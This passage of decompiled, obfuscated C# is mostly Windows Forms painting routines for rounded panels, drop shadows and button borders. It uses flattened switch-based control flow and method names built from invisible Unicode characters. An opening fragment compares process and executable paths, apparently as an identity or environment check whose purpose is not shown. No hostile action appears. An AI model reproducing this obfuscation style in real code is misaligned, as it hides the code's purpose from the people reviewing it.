								num3 = num4 ^ ((int)num * -426622788);
								continue;
							}
							case 2u:
								goto end_IL_00a0;
							}
							goto IL_009b;
							continue;
							end_IL_00a0:
							break;
						}
						break;
					}
				}
			}
			catch
			{
			}
			return true;
		}

		static Process _202E_200F_206A_202D_206D_206D_202C_206B_206C_206C_206F_206D_202D_202A_202E_200B_200C_206D_200E_202E_206D_206D_206B_206B_200D_206F_200D_202B_206F_200C_206D_202E_202D_206E_200C_200D_206D_202B_200E_206D_202E(int P_0)
		{
			return Process.GetProcessById(P_0);
		}

		static ProcessModule _202A_202D_202A_200F_206E_202E_202C_202B_202C_206E_202B_206F_202A_206D_206F_202B_206D_202C_200F_202C_206E_200D_200C_206D_206B_206C_202E_206D_200E_200C_206C_200B_202D_206C_202C_202C_206A_202A_200B_200C_202E(Process P_0)
		{
			return P_0.MainModule;
		}

		static string _202A_202E_202D_206F_202D_200D_200D_202E_202A_202B_206D_200E_206F_202A_200B_200F_206A_206A_206C_200D_200C_206E_206F_200B_206F_200F_200D_206B_202C_202D_202A_202A_200B_202E_202A_202A_200B_206C_202D_202E(ProcessModule P_0)
		{
			return P_0.FileName;
		}

		static string _206F_202B_200E_200C_202D_202D_200C_200B_202A_206E_206F_202C_200B_200F_200D_200D_206D_206E_202A_202B_200D_206E_200D_206B_200B_200E_202B_206F_202C_200B_206C_206B_206E_200B_206E_206C_202E_202D_206A_202C_202E(string P_0)
		{
			return Path.GetFileNameWithoutExtension(P_0);
		}

		static bool _200C_206F_206E_202D_200F_202B_206C_200E_200B_206A_202D_206D_206A_202C_200B_200C_200C_200E_202C_202E_206F_206A_200B_200B_206E_200D_206F_206F_202E_200E_200B_200F_202E_206C_202B_206A_200D_206A_200C_202A_202E(string P_0, string P_1, StringComparison P_2)
		{
			return string.Equals(P_0, P_1, P_2);
		}

		static int _202C_206F_202A_202B_206A_206A_200C_206F_206D_206C_206B_202B_202B_200D_206D_200C_206B_200D_206B_206B_202D_206A_200C_202B_200B_200D_200F_202D_200E_206F_202B_206D_200E_202C_200F_200E_200E_206D_202C_200F_202E(string P_0)
		{
			return P_0.Length;
		}

		static bool _202E_206F_206E_206D_200D_202B_202C_206A_206C_202D_202C_206E_200D_200D_202A_206C_200F_202C_206F_206E_206C_206D_206F_206F_202C_202E_202D_206D_200F_200B_202B_202E_202A_206E_200B_206F_202E_202A_200D_206D_202E(string P_0, string P_1, StringComparison P_2)
		{
			return P_0.StartsWith(P_1, P_2);
		}

		static char _202B_206C_202A_200F_200F_202B_206D_206B_200B_202B_200F_200E_206B_202B_202E_200B_202D_202E_206E_206F_202C_206A_202E_206D_206F_206D_206B_200F_206D_202E_206B_206B_200E_200E_202C_202E_202B_206F_202D_206A_202E(string P_0, int P_1)
		{
			return P_0[P_1];
		}

		static string _206D_206C_206D_202E_206C_206B_200F_206F_200D_202E_202C_200B_202B_202C_200D_206E_200E_206E_202E_200B_202B_202D_200B_206B_206D_202A_202D_206E_206B_200E_206C_200B_202D_200C_206D_202B_206F_206C_202C_200F_202E()
		{
			return Application.ExecutablePath;
		}
	}

	[CompilerGenerated]
	private sealed class _il
	{
		public Panel _ie;

		public void _gB(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = default;
			while (true)
			{
				int num = 1640883854;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x5A08F9BB)) % 3)
					{
					case 0u:
						break;
					case 1u:
						goto IL_002e;
					default:
					{
						Pen pen = new Pen(_Kj, 1f);
						try
						{
							P_1.Graphics.DrawPath(pen, graphicsPath);
						}
						finally
						{
							if (pen != null)
							{
								while (true)
								{
									IL_0088:
									int num3 = 1099917272;
									while (true)
									{
										switch ((num2 = (uint)(num3 ^ 0x5A08F9BB)) % 3)
										{
										case 0u:
											break;
										default:
											goto end_IL_008d;
										case 2u:
											goto IL_00aa;
										case 1u:
											goto end_IL_008d;
										}
										goto IL_0088;
										IL_00aa:
										((IDisposable)pen).Dispose();
										num3 = ((int)num2 * -1193777147) ^ 0x95043A2;
										continue;
										end_IL_008d:
										break;
									}
									break;
								}
							}
						}
						graphicsPath.Dispose();
						return;
					}
					}
					break;
					IL_002e:
					graphicsPath = _Nd(new Rectangle(0, 0, _ie.Width - 1, _ie.Height - 1), 10);
					num = (int)(num2 * 246585217) ^ -2061541324;
				}
			}
		}

		public void _9h(object P_0, EventArgs P_1)
		{
			try
			{
				_ie.Region = new Region(_Nd(new Rectangle(0, 0, _ie.Width, _ie.Height), 10));
				_ie.Invalidate();
				while (true)
				{
					int num = -131376989;
					while (true)
					{
						uint num2;
						switch ((num2 = (uint)(num ^ -254857790)) % 4)
						{
						case 2u:
							break;
						default:
							return;
						case 1u:
						{
							int num3;
							int num4;
							if (_ie.Parent == null)
							{
								num3 = -473957701;
								num4 = num3;
							}
							else
							{
								num3 = -1680365536;
								num4 = num3;
							}
							num = num3 ^ (int)(num2 * 1022569377);
							continue;
						}
						case 3u:
							_ie.Parent.Invalidate(new Rectangle(_ie.Left - 2, _ie.Top - 2, _ie.Width + 4, _ie.Height + 4), invalidateChildren: false);
							num = ((int)num2 * -83646468) ^ 0x17BC73CE;
							continue;
						case 0u:
							return;
						}
						break;
					}
				}
			}
			catch
			{
			}
		}

		static Graphics _202D_206C_206A_206D_202E_206A_202E_202C_200C_206C_200F_200D_200F_202C_206D_202D_200C_202D_206D_202A_200E_200F_206E_206F_200E_206C_202E_202D_200E_200D_200B_200F_202E_206A_206E_206E_206B_202E_200F_200F_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _202C_200F_202B_202C_202A_202E_206D_206D_200E_202A_206F_202B_202A_202E_202D_200F_206B_206F_202A_200F_200F_202B_200E_200D_206A_202A_206A_206A_200B_206D_200B_206D_206F_206A_202A_200D_200C_202E_200B_200F_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static int _202C_200F_206C_206F_206B_202D_202B_206E_200E_202A_200F_200C_200C_206F_206F_202B_200F_200C_200F_206A_202B_202B_206C_202B_206A_206A_206C_200C_206F_202B_200D_200D_202D_200B_200E_200B_202C_206C_206A_206E_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _206F_202D_202D_202B_200B_202A_200C_200B_202C_202B_202A_200E_202A_206D_200F_206E_202D_206E_202D_200B_202E_202B_202D_202C_202A_200B_200F_202B_202A_200F_206E_206D_200B_206E_202C_206D_202C_200D_202B_200D_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Pen _200B_206A_206D_206A_206D_200F_206A_200E_200D_200E_206E_202D_200C_206C_200F_202A_202C_206A_202D_206B_202C_200B_202B_206A_206F_202C_202C_202D_200C_206D_206D_202D_200D_206B_200F_200B_206A_200B_200B_200C_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _200C_202B_206B_200C_202A_202B_202B_206D_206C_202E_202A_206F_202B_200C_202C_200E_206D_200F_202D_202D_206E_202E_206D_202B_200B_206D_202C_200E_200F_200E_202E_202D_200C_200B_202D_200C_200C_206E_200F_202B_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}

		static void _200B_202A_200B_200B_200F_200C_202A_200F_206C_206D_200F_202B_202E_200D_206A_206D_200C_202B_202B_202C_200B_202C_202D_206A_200F_200C_206E_202D_202A_202E_202C_202C_202E_206F_202D_206D_206E_200B_200C_202D_202E(IDisposable P_0)
		{
			P_0.Dispose();
		}

		static void _206E_202B_202C_200D_206E_202D_206C_206D_206E_200B_206E_200F_202B_200B_202D_202C_206E_202A_200C_202E_200B_200E_206B_200D_202D_200B_206E_202E_202E_202C_206C_206A_206C_200C_206A_202D_206D_200C_202E_202D_202E(GraphicsPath P_0)
		{
			P_0.Dispose();
		}

		static Region _206C_200B_206D_202D_206B_202B_200F_206A_206A_202C_202E_202E_206F_202A_202A_200D_202A_202C_200F_206F_206B_202D_206C_206D_200E_206B_206A_206B_206A_200C_206C_202B_206D_206F_200C_206D_200F_200D_206F_202E_202E(GraphicsPath P_0)
		{
			return new Region(P_0);
		}

		static void _206C_200F_206C_202A_202A_200C_206D_206A_200B_202D_202A_206D_206C_200B_200C_200B_200F_202A_202C_202C_200F_206B_200F_206C_200E_206C_202D_206F_206F_206A_202C_206B_206F_200B_200F_206F_206F_206E_200F_202D_202E(Control P_0, Region P_1)
		{
			P_0.Region = P_1;
		}

		static void _200D_206D_200B_200D_200D_202D_202A_202D_206D_202E_202D_206C_200C_202D_200C_206C_202A_206D_206B_200D_200F_202E_200D_206E_206F_206D_200E_200B_202E_202A_206C_200C_206C_202A_202D_200B_200E_206D_206B_200D_202E(Control P_0)
		{
			P_0.Invalidate();
		}

		static Control _206F_206E_206F_202D_202A_206A_202C_206B_206A_206F_202D_200C_200D_206F_200C_206F_206F_206D_200F_200F_202E_206A_206C_200B_200F_202B_202C_200B_206A_206F_200D_202D_206F_202C_206A_200F_206A_202B_200E_202D_202E(Control P_0)
		{
			return P_0.Parent;
		}

		static int _200F_202A_206D_206D_206C_206C_200C_206C_202B_200B_200F_206F_202A_200E_202D_200E_202A_200E_206A_206B_200E_202C_200B_200E_206D_202D_206D_202A_200D_206B_202A_206E_206C_202E_206A_206B_200C_200F_206F_206F_202E(Control P_0)
		{
			return P_0.Left;
		}

		static int _200D_206D_206B_200F_200C_202C_200E_202A_206A_206D_200C_202B_206F_206A_206B_200D_200F_206E_206D_202C_206A_200B_200E_206E_202D_200B_202A_206F_200B_202C_202A_206B_202B_206C_202E_200B_206C_202D_202C_202C_202E(Control P_0)
		{
			return P_0.Top;
		}

		static void _206E_202B_206C_206F_206F_206C_206E_202B_202A_206E_202A_206D_206C_200D_200C_200C_200E_200E_200E_206F_206E_202E_206A_202A_202C_200F_202A_206F_202D_202E_206F_206E_206C_202A_200B_206C_206C_202C_206E_206C_202E(Control P_0, Rectangle P_1, bool P_2)
		{
			P_0.Invalidate(P_1, P_2);
		}
	}

	[CompilerGenerated]
	private sealed class _wD
	{
		public List<Panel> _3J;

		public void _5E(object P_0, PaintEventArgs P_1)
		{
			Graphics graphics = P_1.Graphics;
			graphics.SmoothingMode = SmoothingMode.AntiAlias;
			using List<Panel>.Enumerator enumerator = _3J.GetEnumerator();
			Rectangle rectangle = default;
			while (enumerator.MoveNext())
			{
				while (true)
				{
					Panel current = enumerator.Current;
					int num = 912146360;
					while (true)
					{
						uint num2;
						switch ((num2 = (uint)(num ^ 0x2956E9B7)) % 8)
						{
						case 0u:
							num = 2023568396;
							continue;
						case 3u:
							break;
						case 4u:
							goto IL_0069;
						case 1u:
							goto IL_0086;
						case 2u:
							goto IL_00a1;
						case 7u:
							goto IL_00c1;
						case 5u:
							rectangle = new Rectangle(current.Left - 4, current.Top - 4, current.Width + 8, current.Height + 8);
							num = (int)((num2 * 220377082) ^ 0xFA6BCE7);
							continue;
						default:
							goto IL_0114;
						}
						break;
						IL_0114:
						GraphicsPath graphicsPath = _Nd(new Rectangle(rectangle.X, rectangle.Y + 5, rectangle.Width, rectangle.Height), 18);
						try
						{
							SolidBrush solidBrush = new SolidBrush(Color.FromArgb(13, _Hj.R, _Hj.G, _Hj.B));
							try
							{
								graphics.FillPath(solidBrush, graphicsPath);
							}
							finally
							{
								if (solidBrush != null)
								{
									while (true)
									{
										IL_017a:
										int num3 = 1292061795;
										while (true)
										{
											switch ((num2 = (uint)(num3 ^ 0x2956E9B7)) % 3)
											{
											case 2u:
												break;
											default:
												goto end_IL_017f;
											case 1u:
												goto IL_019d;
											case 0u:
												goto end_IL_017f;
											}
											goto IL_017a;
											IL_019d:
											((IDisposable)solidBrush).Dispose();
											num3 = ((int)num2 * -1596207344) ^ -782692596;
											continue;
											end_IL_017f:
											break;
										}
										break;
									}
								}
							}
						}
						finally
						{
							if (graphicsPath != null)
							{
								while (true)
								{
									IL_01ba:
									int num4 = 2039966337;
									while (true)
									{
										switch ((num2 = (uint)(num4 ^ 0x2956E9B7)) % 3)
										{
										case 0u:
											break;
										default:
											goto end_IL_01bf;
										case 2u:
											goto IL_01dd;
										case 1u:
											goto end_IL_01bf;
										}
										goto IL_01ba;
										IL_01dd:
										((IDisposable)graphicsPath).Dispose();
										num4 = (int)(num2 * 974248293) ^ -1718979188;
										continue;
										end_IL_01bf:
										break;
									}
									break;
								}
							}
						}
						GraphicsPath graphicsPath2 = _Nd(new Rectangle(rectangle.X, rectangle.Y + 2, rectangle.Width, rectangle.Height), 17);
						try
						{
							SolidBrush solidBrush2 = new SolidBrush(Color.FromArgb(17, _Hj.R, _Hj.G, _Hj.B));
							try
							{
								graphics.FillPath(solidBrush2, graphicsPath2);
							}
							finally
							{
								if (solidBrush2 != null)
								{
									while (true)
									{
										IL_025c:
										int num5 = 1400185757;
										while (true)
										{
											switch ((num2 = (uint)(num5 ^ 0x2956E9B7)) % 3)
											{
											case 0u:
												break;
											default:
												goto end_IL_0261;
											case 2u:
												goto IL_027f;
											case 1u:
												goto end_IL_0261;
											}
											goto IL_025c;
											IL_027f:
											((IDisposable)solidBrush2).Dispose();
											num5 = (int)((num2 * 755153065) ^ 0x12D66C96);
											continue;
											end_IL_0261:
											break;
										}
										break;
									}
								}
							}
						}
						finally
						{
							if (graphicsPath2 != null)
							{
								while (true)
								{
									IL_029d:
									int num6 = 1883709731;
									while (true)
									{
										switch ((num2 = (uint)(num6 ^ 0x2956E9B7)) % 3)
										{
										case 2u:
											break;
										default:
											goto end_IL_02a2;
										case 1u:
											goto IL_02c0;
										case 0u:
											goto end_IL_02a2;
										}
										goto IL_029d;
										IL_02c0:
										((IDisposable)graphicsPath2).Dispose();
										num6 = (int)(num2 * 59882908) ^ -404874446;
										continue;
										end_IL_02a2:
										break;
									}
									break;
								}
							}
						}
						GraphicsPath graphicsPath3 = _Nd(rectangle, 17);
						try
						{
							SolidBrush solidBrush3 = new SolidBrush(_Aj);
							try
							{
								graphics.FillPath(solidBrush3, graphicsPath3);
							}
							finally
							{
								if (solidBrush3 != null)
								{
									while (true)
									{
										IL_02fe:
										int num7 = 794826788;
										while (true)
										{
											switch ((num2 = (uint)(num7 ^ 0x2956E9B7)) % 3)
											{
											case 2u:
												break;
											default:
												goto end_IL_0303;
											case 1u:
												goto IL_0321;
											case 0u:
												goto end_IL_0303;
											}
											goto IL_02fe;
											IL_0321:
											((IDisposable)solidBrush3).Dispose();
											num7 = (int)(num2 * 1932079294) ^ -549231965;
											continue;
											end_IL_0303:
											break;
										}
										break;
									}
								}
							}
						}
						finally
						{
							if (graphicsPath3 != null)
							{
								while (true)
								{
									IL_033f:
									int num8 = 2040009595;
									while (true)
									{
										switch ((num2 = (uint)(num8 ^ 0x2956E9B7)) % 3)
										{
										case 0u:
											break;
										default:
											goto end_IL_0344;
										case 2u:
											goto IL_0362;
										case 1u:
											goto end_IL_0344;
										}
										goto IL_033f;
										IL_0362:
										((IDisposable)graphicsPath3).Dispose();
										num8 = (int)((num2 * 1133891910) ^ 0x2435D84C);
										continue;
										end_IL_0344:
										break;
									}
									break;
								}
							}
						}
						GraphicsPath graphicsPath4 = _Nd(rectangle, 17);
						try
						{
							Pen pen = new Pen(_Ek, 1f);
							try
							{
								graphics.DrawPath(pen, graphicsPath4);
							}
							finally
							{
								if (pen != null)
								{
									while (true)
									{
										IL_03a5:
										int num9 = 486601444;
										while (true)
										{
											switch ((num2 = (uint)(num9 ^ 0x2956E9B7)) % 3)
											{
											case 0u:
												break;
											default:
												goto end_IL_03aa;
											case 2u:
												goto IL_03c8;
											case 1u:
												goto end_IL_03aa;
											}
											goto IL_03a5;
											IL_03c8:
											((IDisposable)pen).Dispose();
											num9 = (int)(num2 * 1658189794) ^ -176139243;
											continue;
											end_IL_03aa:
											break;
										}
										break;
									}
								}
							}
						}
						finally
						{
							if (graphicsPath4 != null)
							{
								while (true)
								{
									IL_03e6:
									int num10 = 508549578;
									while (true)
									{
										switch ((num2 = (uint)(num10 ^ 0x2956E9B7)) % 3)
										{
										case 2u:
											break;
										default:
											goto end_IL_03eb;
										case 1u:
											goto IL_0409;
										case 0u:
											goto end_IL_03eb;
										}
										goto IL_03e6;
										IL_0409:
										((IDisposable)graphicsPath4).Dispose();
										num10 = (int)(num2 * 157121110) ^ -494136657;
										continue;
										end_IL_03eb:
										break;
									}
									break;
								}
							}
						}
						goto end_IL_005a;
						IL_0086:
						if (!current.Visible)
						{
							goto end_IL_005a;
						}
						num = ((int)num2 * -917369580) ^ -1152698386;
						continue;
						IL_00a1:
						if (rectangle.Right < 0)
						{
							goto end_IL_005a;
						}
						num = ((int)num2 * -1583881342) ^ 0x45D6DF0F;
						continue;
						IL_0069:
						if (rectangle.Bottom < 0)
						{
							goto end_IL_005a;
						}
						num = (int)((num2 * 1921902056) ^ 0x2B1810A9);
						continue;
						IL_00c1:
						if (current == null)
						{
							goto end_IL_005a;
						}
						num = (int)((num2 * 1284343877) ^ 0x2C62355);
					}
					continue;
					end_IL_005a:
					break;
				}
			}
		}

		static Graphics _200F_206E_202B_206D_206E_200E_202B_202A_206B_202C_202E_202C_200B_202B_202C_202B_202E_202E_202E_200C_202D_200E_200C_202D_202A_200E_200F_200C_206D_200F_200C_206A_206B_206D_200B_206B_202D_200F_206F_206F_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _200D_200E_202C_202E_202A_200E_206D_206A_206B_202E_200C_202B_200D_206E_200D_206D_200C_206F_202D_200E_202B_206A_200E_202D_200D_202C_202B_206D_206C_200E_200E_202B_206D_200F_202D_206E_206E_206C_206D_206A_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static bool _202B_206D_202E_202D_200E_200B_202D_200C_202B_200D_206D_206C_206B_202D_202A_200B_206B_200C_200F_206E_202C_206F_200F_200C_200E_206C_202D_200F_202D_202D_200F_202B_202D_206A_200E_206F_206C_202E_206B_200F_202E(Control P_0)
		{
			return P_0.Visible;
		}

		static int _200F_202C_200E_200D_206F_206D_206A_206D_200F_206D_206A_202C_200F_206B_206B_206F_206F_206B_206E_206F_206E_206F_200E_202D_200D_202C_200D_206D_202D_206F_206A_202C_202D_202C_200F_202A_206E_202C_206E_200F_202E(Control P_0)
		{
			return P_0.Left;
		}

		static int _206E_200F_200C_206E_200C_202E_202A_200C_202B_206C_200C_206E_200F_206F_206D_200D_202B_200C_200E_200C_200C_200F_206C_202B_200F_200D_200E_200B_202B_200B_200B_200E_202A_206E_206E_206D_202C_200F_202C_206D_202E(Control P_0)
		{
			return P_0.Top;
		}

		static int _202A_206D_200D_206D_206B_206B_202A_202C_200C_206C_206D_200D_200C_200C_200D_206E_202A_202C_206D_200F_206A_200D_200D_200B_202E_200C_206C_200D_206E_202A_206D_206E_200F_206E_202A_200D_200B_200F_206E_200D_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _202D_200B_200B_200C_206B_202C_202A_200F_200B_206B_206F_206D_202C_200B_206A_202E_200D_200D_206F_202B_206A_206B_202E_206D_200B_202D_200B_200D_206C_200B_206E_200E_202B_202D_206C_200B_200C_202C_202C_206E_202E(Control P_0)
		{
			return P_0.Height;
		}

		static SolidBrush _206D_202B_202D_206C_200E_202C_206F_202E_200E_206B_200F_200D_206D_206A_206C_206F_200D_200B_200F_202D_200C_200E_202C_206D_202E_202C_206E_200F_206E_206A_206C_200D_206F_206B_200F_206D_206B_206C_206D_206D_202E(Color P_0)
		{
			return new SolidBrush(P_0);
		}

		static void _202B_200D_202B_200D_200E_202D_206A_200F_200C_202E_206D_202C_200D_202C_206B_206C_206B_206A_202E_200B_202D_200F_200C_202E_202E_206C_200D_206C_200B_202B_202E_200E_202E_206F_206F_206C_206A_200D_202E_202A_202E(Graphics P_0, Brush P_1, GraphicsPath P_2)
		{
			P_0.FillPath(P_1, P_2);
		}

		static void _206A_206B_202D_206D_206A_200C_206E_206E_200B_206B_202C_206B_200F_202E_202E_202B_202B_200B_202E_202D_202D_206B_200D_206C_206D_206E_202E_206B_202E_202E_206A_200E_200D_206A_200C_206A_206F_200C_202E_202A_202E(IDisposable P_0)
		{
			P_0.Dispose();
		}

		static Pen _206F_202A_206B_206A_202A_202B_200C_206C_206C_202A_206F_206F_200E_200E_200F_202B_206E_206A_202E_206C_206B_206D_200F_202A_206E_200E_200D_206F_202D_206B_200C_200E_206D_202E_200E_200F_200D_202A_200F_206A_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _202C_202D_202B_202E_200B_200E_206F_200C_200B_206C_202D_200E_206A_206B_206A_200E_206A_206B_200D_206C_206A_206B_202C_206A_200E_206D_202C_206F_206A_200D_206D_206A_202E_202E_206C_200D_206B_202E_206C_200C_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}
	}

	[CompilerGenerated]
	private sealed class _Si
	{
		public Panel _qA;

		public void _4j(object P_0, PaintEventArgs P_1)
		{
			Graphics graphics = P_1.Graphics;
			int width = default;
			while (true)
			{
				int num = 237533234;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x2D7E8FC1)) % 4)
					{
					case 0u:
						break;
					case 3u:
						graphics.SmoothingMode = SmoothingMode.AntiAlias;
						num = (int)(num2 * 565940518) ^ -1236043079;
						continue;
					case 2u:
						width = _qA.Width;
						num = (int)(num2 * 498507611) ^ -1099324318;
						continue;
					default:
					{
						int height = _qA.Height;
						GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, width - 1, height - 1), 10);
						try
						{
							Pen pen = new Pen(_bC, 1f);
							try
							{
								graphics.DrawLine(pen, 12, height - 2, width - 13, height - 2);
							}
							finally
							{
								if (pen != null)
								{
									while (true)
									{
										IL_00ad:
										int num3 = 1516587676;
										while (true)
										{
											switch ((num2 = (uint)(num3 ^ 0x2D7E8FC1)) % 3)
											{
											case 0u:
												break;
											default:
												goto end_IL_00b2;
											case 1u:
												goto IL_00d0;
											case 2u:
												goto end_IL_00b2;
											}
											goto IL_00ad;
											IL_00d0:
											((IDisposable)pen).Dispose();
											num3 = (int)((num2 * 1759063275) ^ 0xDA1BC1D);
											continue;
											end_IL_00b2:
											break;
										}
										break;
									}
								}
							}
							Pen pen2 = new Pen(_qi, 1f);
							try
							{
								graphics.DrawLine(pen2, 12, 1, width - 13, 1);
							}
							finally
							{
								if (pen2 != null)
								{
									while (true)
									{
										IL_010f:
										int num4 = 1369205011;
										while (true)
										{
											switch ((num2 = (uint)(num4 ^ 0x2D7E8FC1)) % 3)
											{
											case 0u:
												break;
											default:
												goto end_IL_0114;
											case 1u:
												goto IL_0132;
											case 2u:
												goto end_IL_0114;
											}
											goto IL_010f;
											IL_0132:
											((IDisposable)pen2).Dispose();
											num4 = (int)((num2 * 787272113) ^ 0x706F7ED2);
											continue;
											end_IL_0114:
											break;
										}
										break;
									}
								}
							}
							Pen pen3 = new Pen(_Ek, 1f);
							try
							{
								graphics.DrawPath(pen3, graphicsPath);
								return;
							}
							finally
							{
								if (pen3 != null)
								{
									while (true)
									{
										IL_016a:
										int num5 = 1921193353;
										while (true)
										{
											switch ((num2 = (uint)(num5 ^ 0x2D7E8FC1)) % 3)
											{
											case 2u:
												break;
											default:
												goto end_IL_016f;
											case 1u:
												goto IL_018d;
											case 0u:
												goto end_IL_016f;
											}
											goto IL_016a;
											IL_018d:
											((IDisposable)pen3).Dispose();
											num5 = ((int)num2 * -1360361692) ^ 0x74650C88;
											continue;
											end_IL_016f:
											break;
										}
										break;
									}
								}
							}
						}
						finally
						{
							if (graphicsPath != null)
							{
								while (true)
								{
									IL_01aa:
									int num6 = 746703498;
									while (true)
									{
										switch ((num2 = (uint)(num6 ^ 0x2D7E8FC1)) % 3)
										{
										case 2u:
											break;
										default:
											goto end_IL_01af;
										case 1u:
											goto IL_01cd;
										case 0u:
											goto end_IL_01af;
										}
										goto IL_01aa;
										IL_01cd:
										((IDisposable)graphicsPath).Dispose();
										num6 = (int)(num2 * 1683865466) ^ -1508331879;
										continue;
										end_IL_01af:
										break;
									}
									break;
								}
							}
						}
					}
					}
					break;
				}
			}
		}

		static Graphics _200D_206C_202A_206F_202E_202B_202C_202C_206F_200E_200B_206D_202D_206E_202C_206A_206B_200E_206A_200B_206B_206D_202A_202D_200C_206D_202B_200C_202C_200D_206A_206F_200F_200B_202D_206A_206F_206F_206B_200D_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _202D_200D_200F_206F_206A_200D_206A_206D_200D_200B_206E_200C_202B_202E_202C_206A_202C_200B_206B_206C_202B_200C_206B_206E_202B_206B_202B_206E_200E_206C_206B_206E_200E_206D_200D_200E_206F_206D_206D_206D_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static int _206C_200E_206D_200B_206F_202D_202C_202B_206C_202C_200B_206E_202D_202B_202B_206C_202C_200E_200B_200B_206E_200B_206B_206F_200D_202B_206C_202E_200C_200D_206A_206A_206D_200C_200C_200C_202A_202D_206C_202C_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _206B_200E_206A_206D_206E_202B_200B_202E_202A_202E_206B_206B_200D_200F_202E_200E_202E_206F_206E_202C_206A_200B_202E_202D_200E_206F_202D_206E_202C_206B_202A_202C_206E_200D_202A_202A_206C_202A_202C_200F_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Pen _206D_200D_202E_202C_206C_206E_202B_200C_206C_200D_200B_206C_200D_200C_200B_200E_200C_200C_200D_202A_202B_206F_200E_206F_202E_202D_202E_200E_200C_206D_202A_206B_202B_206F_206C_202B_202B_202C_200F_202D_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _202D_202C_206E_200B_200F_202E_202B_200C_206B_200C_200B_206C_206C_202B_200B_200B_206B_206B_200F_202A_202B_206B_200D_200F_200D_200B_200C_202B_200C_200E_202D_200E_202A_202D_200D_202A_202E_206B_200F_202E_202E(Graphics P_0, Pen P_1, int P_2, int P_3, int P_4, int P_5)
		{
			P_0.DrawLine(P_1, P_2, P_3, P_4, P_5);
		}

		static void _202D_206B_200C_206E_202E_200B_206F_202C_206F_202E_202E_206C_200D_206D_206E_206A_200F_200D_200C_206C_202C_200C_206F_206D_200F_206B_206A_202D_206C_200C_206F_206E_202A_206D_206A_200F_206E_200F_202A_200C_202E(IDisposable P_0)
		{
			P_0.Dispose();
		}

		static void _206D_206F_200B_200E_200C_202A_202E_202A_200F_200B_206B_206F_200E_206A_200F_206D_200C_202B_200E_202D_206C_206D_206C_202D_202A_200C_200E_202D_200E_206D_200F_200F_206D_200C_206E_200D_202A_200B_200F_202D_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}
	}

	[CompilerGenerated]
	private sealed class _FH
	{
		public Button _mC;

		public void _nD(object P_0, PaintEventArgs P_1)
		{
			if (!_mC.Enabled)
			{
				goto IL_000d;
			}
			goto IL_0045;
			IL_000d:
			int num = 1608290692;
			goto IL_0012;
			IL_0012:
			int width = default;
			Graphics graphics = default;
			uint num2;
			switch ((num2 = (uint)(num ^ 0x56573055)) % 4)
			{
			case 2u:
				break;
			case 1u:
				return;
			case 0u:
				goto IL_0045;
			default:
			{
				int height = _mC.Height;
				GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, width - 1, height - 1), 8);
				try
				{
					Color backColor = _mC.BackColor;
					float num3 = ((float)(int)backColor.R * 0.299f + (float)(int)backColor.G * 0.587f + (float)(int)backColor.B * 0.114f) / 255f;
					Color color = default;
					Color color2 = default;
					Color color3 = default;
					while (true)
					{
						int num4 = 849863745;
						while (true)
						{
							switch ((num2 = (uint)(num4 ^ 0x56573055)) % 7)
							{
							case 3u:
								break;
							case 6u:
							{
								int num9;
								int num10;
								if (num3 >= 0.55f)
								{
									num9 = 716052430;
									num10 = num9;
								}
								else
								{
									num9 = 723483221;
									num10 = num9;
								}
								num4 = num9 ^ (int)(num2 * 1762770060);
								continue;
							}
							case 0u:
								color = _LH;
								color2 = _2e;
								num4 = 806160549;
								continue;
							case 5u:
								num4 = (int)((num2 * 268674046) ^ 0x47C20081);
								continue;
							case 1u:
								color = ControlPaint.Light(backColor, 0.3f);
								color2 = ControlPaint.Dark(backColor, 0.3f);
								color3 = Color.FromArgb(64, 0, 0, 0);
								num4 = ((int)num2 * -894432991) ^ -2123647914;
								continue;
							case 4u:
								color3 = _UB;
								num4 = ((int)num2 * -2027821921) ^ -1408119925;
								continue;
							default:
							{
								Pen pen = new Pen(color, 1f);
								try
								{
									graphics.DrawLine(pen, 9, 1, width - 10, 1);
								}
								finally
								{
									if (pen != null)
									{
										while (true)
										{
											IL_01be:
											int num5 = 728468174;
											while (true)
											{
												switch ((num2 = (uint)(num5 ^ 0x56573055)) % 3)
												{
												case 2u:
													break;
												default:
													goto end_IL_01c3;
												case 1u:
													goto IL_01e1;
												case 0u:
													goto end_IL_01c3;
												}
												goto IL_01be;
												IL_01e1:
												((IDisposable)pen).Dispose();
												num5 = ((int)num2 * -962660020) ^ 0x9CDAC15;
												continue;
												end_IL_01c3:
												break;
											}
											break;
										}
									}
								}
								Pen pen2 = new Pen(color2, 1f);
								try
								{
									graphics.DrawLine(pen2, 9, height - 1, width - 10, height - 1);
								}
								finally
								{
									if (pen2 != null)
									{
										while (true)
										{
											IL_0221:
											int num6 = 630005418;
											while (true)
											{
												switch ((num2 = (uint)(num6 ^ 0x56573055)) % 3)
												{
												case 2u:
													break;
												default:
													goto end_IL_0226;
												case 1u:
													goto IL_0244;
												case 0u:
													goto end_IL_0226;
												}
												goto IL_0221;
												IL_0244:
												((IDisposable)pen2).Dispose();
												num6 = (int)(num2 * 136281197) ^ -1094080305;
												continue;
